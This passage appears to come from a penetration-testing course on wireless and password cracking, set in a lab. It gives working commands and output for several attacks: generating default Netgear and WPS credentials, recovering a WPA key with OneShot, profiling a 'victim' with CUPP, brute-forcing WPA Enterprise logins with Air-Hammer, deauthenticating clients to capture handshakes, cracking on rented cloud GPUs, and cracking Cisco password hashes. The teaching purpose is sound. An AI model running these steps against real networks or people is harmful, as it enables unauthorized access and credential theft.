grep -i "9C-C9-EB" /var/lib/ieee-data/oui.txt

9C-C9-EB   (hex)                NETGEAR
```

As shown in the output above, the manufacturer of the access point is identified as `NETGEAR`. The same list is also available at the official [IEEE website](https://standards-oui.ieee.org/oui/oui.txt).

---

#### Netgear Default Password Patterns

Netgear devices are known to use a specific format for their default passwords: `{adjective}{noun}{3 digits}`. 

This results in passwords with a structure similar to the examples below:

- `sleeksalamander113`
- `abandonedelephant556`

These combinations are designed to be unique yet memorable. However, the predictability this introduces can be exploited during password cracking attempts.

There are numerous publicly available resources to assist with cracking Netgear-style default password. A great example is the [netgear_hashcat_wordlist](https://github.com/LivingInSyn/netgear_hashcat_wordlist.git) created by `LivingInSyn` on GitHub. This repository provides a pre-generated wordlist based on the known pattern used by Netgear, optimized for use with tools like Hashcat.

To use this wordlist, we will first clone the repository and navigate to the appropriate directory.

```shell
git clone https://github.com/LivingInSyn/netgear_hashcat_wordlist.git
cd netgear_hashcat_wordlist/wordlists
```

Next, we can write a simple Bash script to manually combine the wordlists along with the numbers. This offers more control and allows us to create a fully customized wordlist.

```bash
#!/bin/bash

# Wordlists
wordlist1="adjectives.txt"
wordlist2="nouns.txt"
wordlist3="numbers.txt"

output="Netgear_Default.txt"

# Clear the output file if it exists
> "$output"

# adjective + noun + number
while IFS= read -r adj; do
  while IFS= read -r noun; do
    while IFS= read -r num; do
      echo "${adj}${noun}${num}" >> "$output"
    done < "$wordlist3"
  done < "$wordlist2"
done < "$wordlist1"
```

This is the same logic we apply when building Netgear-style default passwords.

---

Instead of manually generating default Netgear passwords, we can leverage an existing tool developed by the community. The [Netgear Password Constructinator](https://github.com/redsquirrel7/Netgear-Password-Constructinator) by `redsquirrel7` automates the generation of potential default passwords used by Netgear routers. The `adjectives.txt` and `nouns.txt` files used by this script are significantly larger than those in other repositories. As a result, it generates a much larger wordlist, with a better chance of containing the correct default password.

```shell
python3 NPCinator.py > passwords.txt
```

This script uses adjectives and nouns to generate passwords and saves the output to `passwords.txt` file.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"> In the lab environment, avoid running the tool for more than 30–40 seconds to prevent generating excessively large wordlists. Prolonged execution can lead to high disk usage and increased load on the infrastructure.
        </p>
    </div>
</div>


---

In the following table, we have included links to repositories that host Wi-Fi default password generators. These tools are useful when targeting access points that may still be using vendor-assigned credentials. Feel free to explore and use them as needed during assessments. We also recommend maintaining and expanding your own collection over time to support future engagements.

|**Link**|**Description**|
|-|-|
| [Smart Password Generator](https://github.com/ahmdrz/wifi-password-generator)  | Generates wordlist based on salt, MAC and BSSID of the target |
| [IMEI Password Generator](https://github.com/RealEnder/imeigen) | WPA-PSK default password candidates generator for mobile broadband WIFI routers, based on `IMEI` |
| [Time Warner/Spectrum Routers Cracker](https://github.com/datagoboom/twcracker) | Default Password Generator for `Time Warner` / `Spectrum` Routers |
| [Wifi-WPA-Keyspace-List](https://github.com/sheimo/Wifi-WPA-Keyspace-List) | A list of various routers default WPA key space |

---

### Default WPS Pin

The `WPSPin` tool can be used to generate default WPS PINs for a target router. It supports a variety of known WPS PIN generation algorithms and only requires the BSSID (MAC address) of the wireless network. Once provided, WPSPin outputs a list of likely default PINs. You can install it directly from the [source repository](https://github.com/drygdryg/wpspin.git).

Once WPSPin is installed, we can issue the following command to generate the default WPS PIN. 

```shell
wpspin D4:BF:7F:EB:29:D2

Found 1 PIN(s)
PIN        Name
99956042   Static PIN — Onlime
```

WPSPin can also generate a variety of potential WPS PINs for valid BSSIDs when the `-A` flag is used.

```shell
wpspin -A D4:BF:7F:EB:29:D2

Found 49 PIN(s)
PIN        Name
77215369   24-bit PIN
<SNIP>
12345670   Static PIN — Cisco
68175542   Static PIN — DSL-2740R
95661469   Static PIN — Realtek 1
95719115   Static PIN — Realtek 2
48563710   Static PIN — Realtek 3
20854836   Static PIN — Upvel
```

Once a valid PIN is identified, tools such as `Reaver` or `OneShot` can be used to recover the corresponding WPA-PSK.

```shell
python3 oneshot.py -i wlan0mon -b D4:BF:7F:EB:29:D2 -p 99956042

[*] Running wpa_supplicant…
[*] Running wpa_supplicant…
[*] Trying PIN '99956042'…
[*] [0] Scanning…
<SNIP>
[*] [-30] Received WPS Message M5
[+] The first half of the PIN is valid
[*] [-30] Sending WPS Message M6…
[*] [-30] Received WPS Message M7
[+] WPS PIN: '99956042'
[+] WPA PSK: '<SNIP>'
[+] AP SSID: 'HackTheWireless'
```


# Generating Wordlists

---

There are several effective techniques for generating wordlists, each tailored to specific scenarios, This section explores how to create custom wordlists by leveraging personal information (such as names, birthdays, pets, and hobbies), scraping context-specific content from websites, and defining parameters like character sets and password lengths. These approaches all lead to the creation of more targeted wordlists, increasing the chances of success during password cracking attempts.

---


### Generating Personalized Wordlists

`CUPP` (Common User Passwords Profiler) is a tool for generating highly customized wordlists using personal information, typically gathered through social engineering and OSINT techniques. Since many users incorporate familiar details like birthdates, phone numbers, or pet names into their passwords, CUPP automates the process of combining this information into realistic password candidates. These wordlists are especially useful when targeting personal accounts, such as social media profiles or email logins.

#### Using CUPP
```shell
cupp [-h] [-i | -w FILENAME | -l | -a | -v] [-q]
```

- `-h`: Shows the help message and exit
- `-i`: Interactive questions for user password profiling
- `-w`: Use this option to improve existing dictionary, or WyD.pl output to make some pwnsauce
- `-l`: Download huge wordlists from repository
- `-a`: Parse default usernames and passwords directly from Alecto DB.
- `-v`: Shows the version of this program.
- `-q`: Runs cupp in quiet mode


CUPP comes pre-installed on Parrot OS, and is also available through its [official repository](https://github.com/Mebus/cupp). To use it interactively, the `-i` option launches CUPP in a guided mode, prompting us to input relevant information about the target.

```shell
cupp -i

[+] Insert the information about the victim to make a dictionary
[+] If you don't know all the info, just hit enter when asked! ;)

> First Name: roger
> Surname: penrose
> Nickname:      
> Birthdate (DDMMYYYY): 11051972

> Partners) name: beth
> Partners) nickname:
> Partners) birthdate (DDMMYYYY):

> Child's name: john
> Child's nickname: johnny
> Child's birthdate (DDMMYYYY):

> Pet's name: tommy
> Company name: INLANE FREIGHT

> Do you want to add some key words about the victim? Y/[N]: Y
> Please enter the words, separated by comma. [i.e. hacker,juice,black], spaces will be removed: sysadmin,linux,86391512
> Do you want to add special chars at the end of words? Y/[N]:
> Do you want to add some random numbers at the end of words? Y/[N]:
> Leet mode? (i.e. leet = 1337) Y/[N]:

[+] Now making a dictionary...
[+] Sorting list and removing duplicates...
[+] Saving dictionary to roger.txt, counting 2419 words.
[+] Now load your pistolero with roger.txt and shoot! Good luck!
```

The example above shows how data for the user `Roger Penrose` was provided. Any fields left blank are simply ignored, allowing CUPP to function even with partial information. Once all inputs are processed, a wordlist is built based on the provided details. Users can enhance the output with options like appending random characters or enabling `Leet` mode, which substitutes letters with similar looking numbers. CUPP can also fetch common names from various online databases using the `-l` option.

---


### Generating Wordlists from a Website

`CeWL` (Custom Word List Generator) is another popular tool, used to create custom-tailored wordlists by crawling a target website and extracting the words it contains. This makes CeWL a fantastic choice for attacks involving individuals or organizations that are likely to choose passwords related to familiar topics or branding.

People often derive passwords from subjects they frequently write about, reference, or associate with. For example, a blogger focused on wildlife may use terms like "forest," "tiger," or "trail" in their passwords. Likewise, an employee of a tech company may select passwords tied to their work environment such as "router," "firewall," or "ethernet". These types of domain-specific terms are often scattered across corporate websites, product pages, and blog posts. 

#### Using CeWL 
```shell
cewl -d <depth> -m <min_word_length> -w <output_file> <target_url>
```

- `-d`: Sets how deep CeWL should spider through the website’s links.
- `-m`: Sets the minimum length of the words to include (useful to align with password policies).
- `-w`: Defines the output file where the generated wordlist will be saved.
- `<target_url>`: The URL of the website to scan.


To generate a wordlist from the website `http://logistics.local`, we can use a command similar to the one below. 

```shell
cewl http://logistics.local -d 4 -m 8 --lowercase -w inlane.wordlist

CeWL 5.5.2 (Grouping) Robin Wood (robin@digi.ninja) (https://digi.ninja/)
```

Since WPA2 passwords are typically between `8` and `63` characters in length, we specify the minimum word length using the `-m` option (e.g., -m 8) to include only words that are at least 8 characters long. This helps in creating a more focused and relevant wordlist for cracking WPA2 passwords.

---

### Generating Wordlists based on Parameters 


`Crunch` is a powerful utility used to generate custom wordlists based on specific criteria such as word length, character set, or predefined patterns. It performs both permutations and combinations, making it especially useful whenever the password structure is partially known.

Crunch is pre-installed on Parrot OS, and can also be found [here](https://sourceforge.net/projects/crunch-wordlist/). 

#### Using Crunch
```shell
crunch <min_length> <max_length> <charset> -t <pattern> -o <output_file>
```

- `<min_length>` and `<max_length>`: Defines the minimum and maximum length of the generated passwords.
- `<charset>`: Defines which characters to include (e.g., lowercase, uppercase, digits, symbols).
- `-t <pattern>`: Specifies a pattern to follow when generating passwords.
- `-o <output_file>`: Saves the output to a specified file.


Pattern Placeholders (Used with -t option):
- `@` → Lowercase letters (a–z)
- `,` → Uppercase letters (A–Z)
- `%` → Numbers (0–9)
- `^` → Symbols (e.g., !, @, #)


To generate an `8-character` password list that starts with `Ab` and is followed by `6 digits`, we can run crunch with following arguments:

```shell
crunch 8 8 0123456789 -t Ab%%%%%% -o number_passwords.txt

Crunch will now generate the following amount of data: 9000000 bytes
8 MB
0 GB
0 TB
0 PB
Crunch will now generate the following number of lines: 1000000 

crunch: 100% completed generating output
```

This command will generate passwords such as `Ab123456` and `Ab654321`.

---


# Generating Usernames

When conducting brute-force attacks against WPA Enterprise networks, having a list of valid usernames is required. One helpful tool for generating such lists is [username-anarchy](https://github.com/urbanadventurer/username-anarchy), which can produce a wide variety of username formats based on user-defined inputs, regional conventions, and wordlists of given or family names.

Usernames can often be obtained during the reconnaissance phase, often through techniques such as:

- `Social Media Mining`: Gathering employee names by scraping public profiles on platforms like LinkedIn, Facebook, or other social networks.
- `Metadata Extraction`: Analyzing file metadata from documents such as PDFs, Word files, and Excel spreadsheets. Tools like FOCA can automate this process, revealing embedded information such as usernames, author names, and file paths.

---

### Using username-anarchy

The `username-anarchy` tool will automatically generate multiple username permutations from a given first and last name. These combinations span common naming conventions such as `first.last`, `f.last`, `lastf`, and more.

```shell
./username-anarchy David Smith

david
davidsmith
david.smith
davidsmi
davismit
davids
d.smith
dsmith
sdavid
s.david
smithd
smith
smith.d
smith.david
ds
```

We can also use the `--list-formats` option to display all available username formats supported by the tool. This allows us to generate usernames in a specific format based on our requirements.

```shell
./username-anarchy --list-formats

Plugin name         	Example
--------------------------------------------------------------------------------
first               	anna
firstlast           	annakey
first.last          	anna.key
firstlast[8]        	annakey
firstl              	annak
f.last              	a.key
flast               	akey
lfirst              	kanna
l.first             	k.anna
lastf               	keya
last                	key
last.f              	key.a
last.first          	key.anna
FLast               	AKey
first1              	anna0,anna1,anna2
fl                  	ak
fmlast              	abkey
firstmiddlelast     	annaboomkey
fml                 	abk
FL                  	AK
FirstLast           	AnnaKey
First.Last          	Anna.Key
Last                	Key
FML                 	ABK
```

Similarly, we can use the `--country` option followed by the country name, along with the `--auto` flag to produce usernames that reflect the naming conventions specific to that country.

```shell
./username-anarchy --country france --auto

martin
bernard
thomas
durand
richard
robert
petit
moreau
dubois
simon
martinsmith
martinjohnson
```

If we're starting with an existing username, the `--recognise` feature attempts to identify its underlying format, allowing us to recreate similar usernames for other users within the same environment.

```shell
./username-anarchy --recognise j.smith

Recognising j.smith. This can take a while.
Username format j.smith recognised. Plugin name: f.last
```

---

### Performing the Attack

To carry out an online brute-force attack against a `WPA Enterprise` network, the first step is to capture the EAP handshake. This handshake contains valuable information such as the `username`, `domain name`, and the `authentication certificate`. Once the handshake is captured, tools like `Wireshark` can be used to inspect the traffic. Here, we can look for a packet labeled as `Response, Identity`. Within this packet, we should see the username in the format `Domain\Username`.

![Wireshark capture showing EAP protocol traffic. Frame 1301 highlights a response with identity "HTB\cindy.walker."](images/module-312-005.png)

Next, after identifying the username, we can use the `username-anarchy` tool with the `--recognise` option to determine the username format. This helps confirm the pattern used for account names, which can assist in generating additional valid usernames.

```shell
./username-anarchy --recognise cindy.walker

Recognising cindy.walker. This can take a while.
Username format cindy.walker recognised. Plugin name: first.last
```

Based on the output above, we have identified the username format as `first.last`. Once we've confirmed the username format, we can proceed to discover additional usernames associated with the target organization (e.g., inlanefreight.local). 

![Profile cards for teachers: Sophia Rose (UX), Cindy Walker (Graphic), David Hutson (Full Stack), Stella Blair (Digital Animation). Social media icons below each.](images/module-312-006.png)

These names can then be processed again using the `username-anarchy` tool with the `--select-format` option to convert them into the previously identified format, generating a list of potentially valid usernames.

```shell
./username-anarchy --input-file ./user-names.txt  --select-format first.last

sophia.rose
cindy.walker
david.hutson
stella.blair
```

We can save the generated list of usernames to a file (e.g., `usernames.txt`). To prepare the list for WPA Enterprise attacks, we also need to prepend each line with the appropriate domain prefix (e.g., `HTB\`). This can be done using the following Bash script:

```bash
#!/bin/bash

input_file="usernames.txt"
output_file="formatted_usernames.txt"
domain="HTB"

while IFS= read -r line; do
  echo "${domain}\\${line}" >> "$output_file"
done < "$input_file"
```


Finally, once we have compiled a list of potentially valid usernames, we can use [Air-Hammer](https://github.com/Wh1t3Rh1n0/air-hammer) to carry out an online brute-force attack against the WPA Enterprise network. Air-Hammer is a purpose-built utility that streamlines authentication attempts by combining known usernames with a supplied password list.

```shell
python2 /opt/air-hammer/air-hammer.py -i wlan1 -e HTB-Corp -p /opt/wordlist.txt -u formatted_usernames.txt

[0]  Trying HTB\sophia.rose:123456...
[1]  Trying HTB\cindy.walker:12345...
[2]  Trying HTB\david.hutson:123456789...
[0]  Trying HTB\sophia.rose:password...
[1]  Trying HTB\cindy.walker:iloveyou...
[2]  Trying HTB\david.hutson:princess...
[0]  Trying HTB\sophia.rose:1234567...
[1]  Trying HTB\cindy.walker:rockyou...
[2]  Trying HTB\david.hutson:12345678...
[!] VALID CREDENTIALS: HTB\sophia.rose:football
[1]  Trying HTB\cindy.walker:chocolate...
```

We can also target a specific user for the brute-force attack by adding their username to a `user.txt` file and executing the attack using the Air-Hammer tool.

```shell
echo "HTB\sophia.rose" > user.txt
python2 /opt/air-hammer/air-hammer.py -i wlan1 -e HTB-Corp -p /opt/wordlist.txt -u user.txt

[0]  Trying HTB\sophia.rose:123456...
[0]  Trying HTB\sophia.rose:12345...
[0]  Trying HTB\sophia.rose:123456789...
[0]  Trying HTB\sophia.rose:password...
[0]  Trying HTB\sophia.rose:iloveyou...
[0]  Trying HTB\sophia.rose:princess...
[0]  Trying HTB\sophia.rose:1234567...
[0]  Trying HTB\sophia.rose:rockyou...
[0]  Trying HTB\sophia.rose:12345678...
[0]  Trying HTB\sophia.rose:abc123...
[0]  Trying HTB\sophia.rose:nicole...
[0]  Trying HTB\sophia.rose:daniel...
[0]  Trying HTB\sophia.rose:babygirl...
[0]  Trying HTB\sophia.rose:basketball...
```


# Precomputation (Rainbow Table) Attack

---

We can accelerate WPA-PSK cracking by performing a precomputation attack using [genpmk](https://github.com/joswr1ght/cowpatty/blob/master/genpmk.1). This tool generates a hash file by precomputing the Pairwise Master Keys (PMKs) from a given wordlist and the target Wi-Fi network's SSID. The resulting hash file can then be used with cowpatty to significantly speed up the cracking process, especially when the SSID is known in advance.

### Planning The Attack

First, we will generate a precomputed hash table of `PMKs` for a known SSID using `genpmk`:

```shell
genpmk -f [wordlist] -d [output_file] -s [SSID]
```

- `-f`: Path to the wordlist (e.g., rockyou.txt)
- `-d`: Output file to store the precomputed PMKs
- `-s`: Target SSID of the Wi-Fi network

Then, we'll use `cowpatty` to match captured handshakes against this `table`.

```shell
cowpatty -d [output_file] -r [capture.pcap] -s [SSID]
```

- `-d`: Precomputed hash file generated by genpmk
- `-r`: Packet capture file containing the 4-way handshake
- `-s`: Same SSID used in the genpmk step

---

### Performing The Attack

We begin by enabling monitor mode on our `wlan0` interface using `airmon-ng`.

```shell
sudo airmon-ng start wlan0

Found 2 processes that could cause trouble.
Kill them using 'airmon-ng check kill' before putting
the card in monitor mode, they will interfere by changing channels
and sometimes putting the interface back in managed mode

    PID Name
    559 NetworkManager
    798 wpa_supplicant

PHY     Interface       Driver          Chipset

phy0    wlan0           rt2800usb       Ralink Technology, Corp. RT2870/RT3070
                (mac80211 monitor mode vif enabled for [phy0]wlan0 on [phy0]wlan0mon)
                (mac80211 station mode vif disabled for [phy0]wlan0)
```

Once our interface is in monitor mode, we use `airodump-ng` to scan for available Wi-Fi networks and their associated clients. Additionally, we use the option `-w WPA` to save the output of the scan into a file.


```shell
airodump-ng wlan0mon -c 1 -w WPA

21:58:02  Created capture file "WPA-01.cap".

 CH  1 ][ Elapsed: 48 s ][ 2024-08-29 21:58 ]

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 80:2D:BF:FE:13:83  -47 100      471       10    0   1   54   WPA2 CCMP   PSK  HackTheBox                                                    

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 80:2D:BF:FE:13:83  8A:00:A9:9B:ED:1A  -29    1 - 5      0      656  EAPOL  HackTheBox
```

We note the target SSID `HackTheBox`, then generate a precomputed PMK hash table for it using `genpmk`. The `-f` option specifies the wordlist, and `-d` defines the output file for the generated hashes.


```shell
genpmk -f /opt/rockyou.txt -d /tmp/hashtable -s HackTheBox

genpmk 1.3 - WPA-PSK precomputation attack. <jwright@hasborg.com>
File /tmp/hashtable does not exist, creating.
key no. 1000: skittles1
key no. 2000: preston1
key no. 3000: shadow13
key no. 4000: 0102030405
key no. 5000: grasshopper
key no. 6000: MAHALKITA
```

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">In the lab environment, it is recommended to generate the precomputed hash table up to key number 30,000 to prevent excessive storage usage and avoid overloading the system.
</p>
    </div>
</div>

Next, we execute a deauthentication attack on connected client using `aireplay-ng`. This forces them to reconnect to the access point, which allows us to capture the 4-way handshake.

```shell
aireplay-ng -0 5 -a 80:2D:BF:FE:13:83 -c 8A:00:A9:9B:ED:1A wlan0mon

21:58:33  Waiting for beacon frame (BSSID: 80:2D:BF:FE:13:83) on channel 1
21:58:33  Sending 64 directed DeAuth (code 7). STMAC: [8A:00:A9:9B:ED:1A] [ 0| 0 ACKs]
21:58:33  Sending 64 directed DeAuth (code 7). STMAC: [8A:00:A9:9B:ED:1A] [ 0| 0 ACKs]
21:58:34  Sending 64 directed DeAuth (code 7). STMAC: [8A:00:A9:9B:ED:1A] [ 0| 0 ACKs]
21:58:35  Sending 64 directed DeAuth (code 7). STMAC: [8A:00:A9:9B:ED:1A] [ 0| 0 ACKs]
21:58:35  Sending 64 directed DeAuth (code 7). STMAC: [8A:00:A9:9B:ED:1A] [ 0| 0 ACKs]
```

Once the handshake has been captured, we use `cowpatty` to match captured handshake against the generated hash table.

```shell
cowpatty -d /tmp/hashtable -r WPA-01.cap -s HackTheBox

cowpatty 4.8 - WPA-PSK dictionary attack. <jwright@hasborg.com>

Collected all necessary data to mount crack against WPA2/PSK passphrase.
Starting dictionary attack.  Please be patient.

The PSK is "<SNIP>".

8381 passphrases tested in 0.06 seconds:  145040.16 passphrases/second
```

As shown in the output above, Cowpatty cracked the password in just `0.6 seconds`. Because the wordlist was precomputed for the target SSID, the cracking process was much faster. While precomputed attacks (rainbow tables) can greatly reduce cracking time, they come with a few drawbacks:

- `SSID-Specific Hashes`: Precomputed tables are only valid for a specific SSID. A unique table must be generated for each target network, making it inefficient for broad attacks.
- `Time-Consuming Generation`: Creating rainbow tables, especially for large wordlists, requires excessive amounts of time and computational resources.
- `High Storage Requirements`: The resulting tables can be quite large, especially when targeting multiple SSIDs or using extensive wordlists.


# Using Cloud for Cracking

---

With the rise of cloud computing platforms like Google Cloud Platform (GCP) and Amazon Web Services (AWS), it’s now possible to rent powerful GPU or CPU instances on demand, enabling large-scale cracking efforts without investing in expensive hardware. Ultimately, the choice between CPU and GPU depends on the type of attack, hash algorithm, budget, and available resources.

In scenarios where local hardware is insufficient or unavailable, we might consider renting resources for password cracking. Graphics cards, especially those suited for hash computation can be costly. Public cloud services, like [Google Cloud Platform (GCP)](https://cloud.google.com/), offer scalable and affordable compute instances with powerful GPUs that can significantly accelerate our cracking tasks.

Important: 

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            <strong>Important:</strong> Use cloud resources only for authorized and ethical testing. Cracking passwords without explicit permission is illegal and a violation of cloud provider terms of service.
        </p>
    </div>
</div>

---

## Setting up the VM instance

In this example, we will use `Google Cloud` to create a virtual machine (VM) for password cracking. However, it is also possible to set up GPU-enabled VMs for the same purpose using other cloud providers such as [Amazon AWS](http://aws.amazon.com/) or [Microsoft Azure](https://azure.microsoft.com/en-us/).

To begin, once logged into the Google Cloud Platform and on the dashboard, click on `Create VM` to start setting up a new virtual machine.

![Product options: Create a VM (Compute Engine), Create a database (Cloud SQL), Run containerized apps (Cloud Run), Create a storage bucket (Cloud Storage), Create a containerized app (Kubernetes Engine), Access services (APIs), Manage game servers (Game Services), Create a network (VPC), Build a mobile or web app (Firebase).](images/module-312-015.png)

This will navigate us to the Compute Engine API page, where we need to click `enable`.

![Compute Engine API interface with a chip icon. Includes a link to "Google Enterprise API" and a button labeled "Try This API."](images/module-312-014.png)

Then, we can click the hamburger icon on the top `left` of the screen and click `vm instances`.

![Google Cloud menu with sections.](images/module-312-013.png)

Once we are here, we can click `create instance`.

![Google Cloud VM Instances page. Options to create or import a VM, refresh, and access help. No instances listed. Description about using Compute Engine for virtual machines. Buttons: "Create Instance" and "Take the Quickstart."](images/module-312-012.png)

Next, we can navigate to the GPUs tab and select the card of our choice. The `Nvidia Tesla K80` series GPU possesses `4992 cores`, and is not too expensive for our purposes. We can also select the amount of GPUs that we desire. For this example we can choose 8, and thus give ourselves `39,936` cores for hash computation.

![Google Cloud VM setup form. Name: gpufy. Region: us-west1 (Oregon). Zone: us-west1-b. Machine configuration: GPUs selected. GPU type: NVIDIA Tesla K80. Number of GPUs: 8. Option to enable Virtual Workstation. Series: N1.](images/module-312-011.png)

Subsequently, we need to choose an image for the virtual machine. In most cases, the default `Debian` image works fine. However, using a Deep Learning image can be beneficial as it comes pre-installed with CUDA runtime libraries, saving setup time. In some instances, OpenCL may still need to be installed manually, but overall, the system should be ready for use.

![Boot disk settings: Name: gpufy. Type: New balanced persistent disk. Size: 10 GB. License type: Free. Image: Debian GNU/Linux 11 (bullseye). Note: Current image requires manual NVIDIA CUDA installation. Option to switch to "GPU-optimized Debian 10 with CUDA 11.0." Button: Change.](images/module-312-010.png)

Once the VM is created, it will appear in the dashboard. To connect to it, simply click the `SSH` button associated with the instance.

![VM instances list showing one entry: Status: active, Name: server, Zone: us-central1-a, Internal IP: 10.128.0.2, External IP: 34.28.93.215, Connect via SSH.](images/module-312-009.png)

This should open a new tab that will automatically connect to our instance.

![SSH-in-browser interface with message: "Transferring SSH keys to the VM." Loading icon displayed.](images/module-312-008.png)

Once we are here, we can run `sudo su` and get root access.

![SSH-in-browser interface showing command prompt: root@server:/home#.](images/module-312-007.png)

Then, we can simply install `hashcat` with the following command

```shell
apt-get install hashcat
```

---

#### Running our Attack

As previously noted, using a cloud-based approach provides access to a significantly higher number of cores. To initiate the attack, we can use the same command as outlined earlier.

```shell
hashcat -a 3 -m 22000 -w 4 hash --increment --increment-max 13 --increment-min 8 -1 likelychars.hcchr ?1?1?1?1?1?1?1?1?1?1?1?1?1
```

This will automatically utilize all of our paid cores, and as such will result in a very high hash rate. Using the cloud can provide us the means of faster cracking without having to establish our physical infrastructure, however it is always important that we do this responsibly and legally.


# Cisco Password Cracking

---

During security assessments, we might come across the configuration files of Cisco routers. These files might be discovered as backup exports stored carelessly on networked machines, embedded within console session logs, or exposed through misconfigured systems. In some cases, we may gain access to a Cisco device directly, especially when default or weak credentials are in use. After gaining console access to a Cisco device, it becomes possible to extract its [active configuration](https://www.cisco.com/en/US/docs/routers/access/800/850/software/configuration/guide/sampconf.html). This is typically done using commands like `show running` or `show running-config`. The goal is to uncover sensitive information such as stored credentials, which can further aid in compromising the environment.

Over time, Cisco has introduced several password types and storage methods for their devices, each offering varying levels of security and encryption. 


| <b>Cisco Password type</b>	|	 <b>Ability to crack</b>	|	 <b>Vulnerability severity</b> |  <b>Recommendation</b> |
| ----------- | ----------- | ----------- | ----------- |
|`Type 0`    |	Immediate	|		Critical |  Do not use  |
|`Type 4`    |	Easy	|		Critical |  Do not use  |
|`Type 5`    |	Medium	|		Medium |  Use only when Types 6, 8, and 9 are not available  |
|`Type 6`    |	Difficult	|		Low |  Use only when reversible encryption is needed, or when Type 8 is not available  |
|`Type 7`    |	Immediate	|		Critical |  Do not use  |
|`Type 8`    |	Difficult	|		Low |  Recommended  |
|`Type 9`    |	Difficult	|		Low |  Recommended  |


---

### Cisco Type 0 Passwords

`Type 0` passwords on Cisco devices are stored in plaintext within the configuration file, meaning they are neither encrypted nor hashed. This makes them highly insecure, as anyone with access to the configuration can read the password directly. For this reason, the NSA and other security standards strongly advise against using Type 0 passwords.

In a Cisco configuration file, a Type 0 password appears as follows:

```config
username tom password 0 P@ssw0rd
```

As shown in above configuration example, the password `P@ssw0rd` is stored as-is, making it easily retrievable and vulnerable to unauthorized access.

---

### Cisco Type 4 Passwords

Introduced around 2013, `Type 4` passwords were intended to strengthen defenses against brute-force attacks by using the Password-Based Key Derivation Function 2 (PBKDF2). However, due to a flawed implementation, Cisco's Type 4 only applies a single iteration of SHA-256 without a salt, severely weakening its security. This makes Type 4 less secure than even `Type 5`, despite being introduced as an improvement. As a result, Cisco deprecated Type 4 in devices running operating systems released after 2013. The NSA strongly advises against using this method due to its vulnerability to password cracking techniques.

In a Cisco configuration file, a Type 4 password appears as follows:

```config
username bob secret 4 g1rTD89b38NIXbGJse.zLc7Cega1TBTlKQNvYDh9Qo6
```

In this case, the password is hashed but not adequately protected, making it an insecure choice for modern deployments. We can attempt to crack the Type 4 Cisco password using `John the Ripper` or `Hashcat` by specifying the appropriate hash format. 

```hash
g1rTD89b38NIXbGJse.zLc7Cega1TBTlKQNvYDh9Qo6
```

```shell
john --format=Raw-SHA256 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

Hashcat identifies this password type under hash mode `5700`, which corresponds to `SHA-256`. To crack it using a dictionary attack, we can use the same input format compatible with John the Ripper. 

```shell
hashcat -m 5700 -O -a 0 hash /usr/share/wordlists/rockyou.txt
```

- `-m 5700`: Specifies the SHA-256 hash mode.
- `-O`: Enables optimized kernels for faster cracking, though it limits password length to 31 characters.
- `-a 0`: Selects a straight dictionary attack mode.
- `/usr/share/wordlists/rockyou.txt`: The path to the wordlist.

Note that although the `-O` option improves performance, it restricts the maximum password length.


---

### Cisco Type 5 Passwords

Introduced in the early 1990s, `Type 5` passwords use the MD5 hashing algorithm with 1,000 iterations and a 32-bit salt. Although it was a common choice at the time, MD5 is no longer considered secure due to its susceptibility to collision attacks. The algorithm is not approved by NIST, and modern hardware can brute-force Type 5 hashes relatively quickly using publicly available tools. Passwords are stored as hashed values within the Cisco device configuration file.

In a Cisco configuration file, a Type 5 (MD5-based) password appears as follows:

```config
username bob secret 5 $1$w1Jm$bCt7eJNv.CjWPwyfWcobP0
```

To crack this hash using John the Ripper in a multithreaded mode, we can use the following command:

```shell
john --format=md5crypt --fork=4 --wordlist=/usr/share/wordlists/rockyou.txt hash
```

This command leverages the `md5crypt` format, splits the task across 4 processes, and uses the popular `rockyou.txt` wordlist. 

Hashcat also supports Type 5 passwords, which fall under hash mode `500`. To perform a Hashcat dictionary attack against this hash, the following command can be used:

```shell
hashcat -m 500 -O -a 0 hash /usr/share/wordlists/rockyou.txt
```

---

### Cisco Type 6 Passwords

`Type 6` passwords use 128-bit AES (Advanced Encryption Standard) for encryption and are reversible, meaning the device can decrypt them to reveal the original plaintext password. Compared to Type 7, Type 6 provides significantly stronger encryption. However, because it's reversible using the original AES password, it should only be used when absolutely necessary. This [Cisco Community guide](https://community.cisco.com/t5/networking-knowledge-base/configuring-type-6-passwords-in-ios-xe/ta-p/4438495) is an excellent resource for configuring Type 6 passwords on Cisco devices running IOS-XE.

To use Type 6 password encryption on a Cisco device, we must first configure a primary AES encryption key and enable AES-based password encryption. This can be done with the following commands:

```console
configure terminal
(config)# password encryption aes
(config)# key config-key password-encrypt MyS3cretkey
(config)# username sentinal password ciscoadmin123
(config)# username mrgrep password mrgrep555
end
```

After this configuration is applied, any plaintext passwords entered will be stored using Type 6 encryption. When we view the cisco configuration, the passwords appear as follows:

```config
username sentinal password 6 fZbe^WdXO`^O[YF`XLCfBV\BK`hMge]HF
username mrgrep password 6 AXSQ]]_MZWLPdhBSP[FAc]E`\`EH`]AGK
```

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The AES key (<b><i>MyS3cretkey</b></i>) used for encryption is not stored in the configuration file. This provides an additional layer of security. However, if this key is <b>compromised</b>, all encrypted passwords can be decrypted.
</p>
    </div>
</div>


---

### Cisco Type 7 Passwords

`Type 7` passwords use a basic alphabetical substitution algorithm based on the [Vigenère cipher](https://en.wikipedia.org/wiki/Vigen%C3%A8re_cipher), which relies on a publicly known `hardcoded key`. This makes the encoding easily reversible using freely available tools online. As a result, these passwords should be considered merely obfuscated rather than securely encrypted. Due to their weak protection, the NSA strongly advises against the use of Type 7 passwords in any secure environment.

In a Cisco configuration file, a Type 7 password appears as follows:

```config
username bob password 7 08116C5D1A0E550516
```

To decrypt a Cisco Type 7 password, we can use the [ciscot7](https://raw.githubusercontent.com/theevilbit/ciscot7/master/ciscot7.py) Python script. For example, to decrypt the password 08116C5D1A0E550516, the following steps would be taken:

```shell
wget https://raw.githubusercontent.com/theevilbit/ciscot7/master/ciscot7.py
python ciscot7.py -d -p 08116C5D1A0E550516
```

This will output the plaintext password corresponding to the given Type 7 hash. There are several websites available that can decrypt Cisco Type 7 passwords online, such as:

- [Firewall.cx](https://www.firewall.cx/cisco/cisco-routers/cisco-type7-password-crack.html): Cisco Type 7 Password Decrypt
